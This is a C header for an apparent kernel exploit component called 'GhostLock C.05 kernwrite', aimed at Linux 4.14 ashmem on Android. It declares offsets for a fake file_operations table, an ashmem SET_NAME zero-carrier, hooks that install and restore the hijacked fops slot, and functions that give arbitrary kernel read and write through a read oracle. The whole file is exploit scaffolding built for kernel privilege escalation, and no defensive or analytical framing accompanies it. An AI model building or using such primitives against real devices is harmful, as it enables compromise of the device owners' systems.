/* SPDX-License-Identifier: GPL-2.0 */
#ifndef GHOSTLOCK_C05_KERNWRITE_H
#define GHOSTLOCK_C05_KERNWRITE_H

#include <stddef.h>
#include <stdint.h>
#include <sys/types.h>

#include "kernwrite_offsets.h"

#ifdef __cplusplus
extern "C" {
#endif

/* The first 11 bytes of ashmem_area::name are not controlled by SET_NAME. */
#define C05_KERNWRITE_ASHMEM_PREFIX_LEN \
    ((size_t)C05_ASHMEM_NAME_SIZE - (size_t)256U)
#define C05_KERNWRITE_FOPS_SIZE 0x78U

/* Linux 4.14 file_operations offsets used by the C.05 fake table. */
#define C05_KERNWRITE_FOPS_LLSEEK_OFF 0x08U
#define C05_KERNWRITE_FOPS_READ_OFF   0x10U
#define C05_KERNWRITE_FOPS_WRITE_OFF  0x18U
#define C05_KERNWRITE_FOPS_IOCTL_OFF  0x48U
#define C05_KERNWRITE_FOPS_COMPAT_IOCTL_OFF 0x50U
#define C05_KERNWRITE_FOPS_MMAP_OFF   0x58U
#define C05_KERNWRITE_FOPS_OPEN_OFF   0x60U
#define C05_KERNWRITE_FOPS_FLUSH_OFF  0x68U
#define C05_KERNWRITE_FOPS_RELEASE_OFF 0x70U

/* A caller-provided oracle is needed for reads.  C.05's configfs read entry
 * cannot be assumed safe on an ashmem file; the caller supplies the visible
 * u32 read (normally a procfs/sysctl endpoint whose data pointer was moved). */
struct c05_kernwrite_read_oracle {
    uint64_t data_address;
    int (*read_u32)(void *opaque, uint32_t *value);
    void *opaque;
};

/* These callbacks deliberately own fake-fops installation and restoration.
 * The helper only supplies the C.05 addresses; it does not claim to be
 * integrated with GhostLock or perform the UAF/write primitive itself. */
struct c05_kernwrite_fops_hooks {
    int (*install)(void *opaque, uint64_t ashmem_misc_fops_slot,
                   uint64_t fake_fops);
    int (*restore)(void *opaque, uint64_t ashmem_misc_fops_slot,
                   uint64_t real_fops);
    void *opaque;
};

struct c05_kernwrite {
    int ashmem_fd;
    uint64_t kernel_base;
    uint64_t armed_oracle;
    int read_armed;
};

enum c05_kernwrite_fops_read_mode {
    /* Safe default matching the stage1 carrier table: .read is NULL. */
    C05_KERNWRITE_FOPS_READ_NULL = 0,
    /* Opt in only after validating configfs_read_bin_file on the target. */
    C05_KERNWRITE_FOPS_READ_CONFIGFS = 1,
};

/* Address helpers: offsets are all from kernwrite_offsets.h, never RMX data. */
uint64_t c05_kernel_addr(uint64_t kernel_base, uint64_t image_offset);
uint64_t c05_ashmem_misc(uint64_t kernel_base);
uint64_t c05_ashmem_misc_fops_slot(uint64_t kernel_base);
uint64_t c05_ashmem_real_fops(uint64_t kernel_base);
uint64_t c05_configfs_read_bin(uint64_t kernel_base);
uint64_t c05_configfs_write_bin(uint64_t kernel_base);
uint64_t c05_ashmem_field(uint64_t ashmem_area, uint64_t field_offset);

/* Build a file_operations image for the caller's fake-fops storage. */
void c05_kernwrite_build_fops(
    void *table, size_t table_size, uint64_t kernel_base,
    enum c05_kernwrite_fops_read_mode read_mode);

/* Open an ashmem-compatible node.  If preferred_path is NULL, scan /dev for
 * a character node sharing /dev/ashmem's device number. */
int c05_kernwrite_open_ashmem(const char *preferred_path,
                              char *used_path, size_t used_path_size);

void c05_kernwrite_init(struct c05_kernwrite *kw, int ashmem_fd,
                        uint64_t kernel_base);

/* SET_NAME zero-carrier and configfs_buffer preparation. */
int c05_ashmem_set_name_zero_carrier(int ashmem_fd,
                                     const void *blob, size_t len);
int c05_kernwrite_prepare(struct c05_kernwrite *kw, uint64_t target,
                          size_t len);

/* Arbitrary write semantics after the caller has installed compatible fops. */
ssize_t c05_kern_write(struct c05_kernwrite *kw, uint64_t target,
                       const void *input, size_t len);

/* Arbitrary read semantics through the caller-provided u32 oracle. */
int c05_kern_read32(struct c05_kernwrite *kw, uint64_t target,
                    const struct c05_kernwrite_read_oracle *oracle,
                    uint32_t *value);
int c05_kern_read64(struct c05_kernwrite *kw, uint64_t target,
                    const struct c05_kernwrite_read_oracle *oracle,
                    uint64_t *value);

/* Invoke caller-owned fake-fops lifecycle hooks. */
int c05_kernwrite_install_fake_fops(
    const struct c05_kernwrite *kw, uint64_t fake_fops,
    const struct c05_kernwrite_fops_hooks *hooks);
int c05_kernwrite_restore_real_fops(
    const struct c05_kernwrite *kw,
    const struct c05_kernwrite_fops_hooks *hooks);

#ifdef __cplusplus
}
#endif

#endif
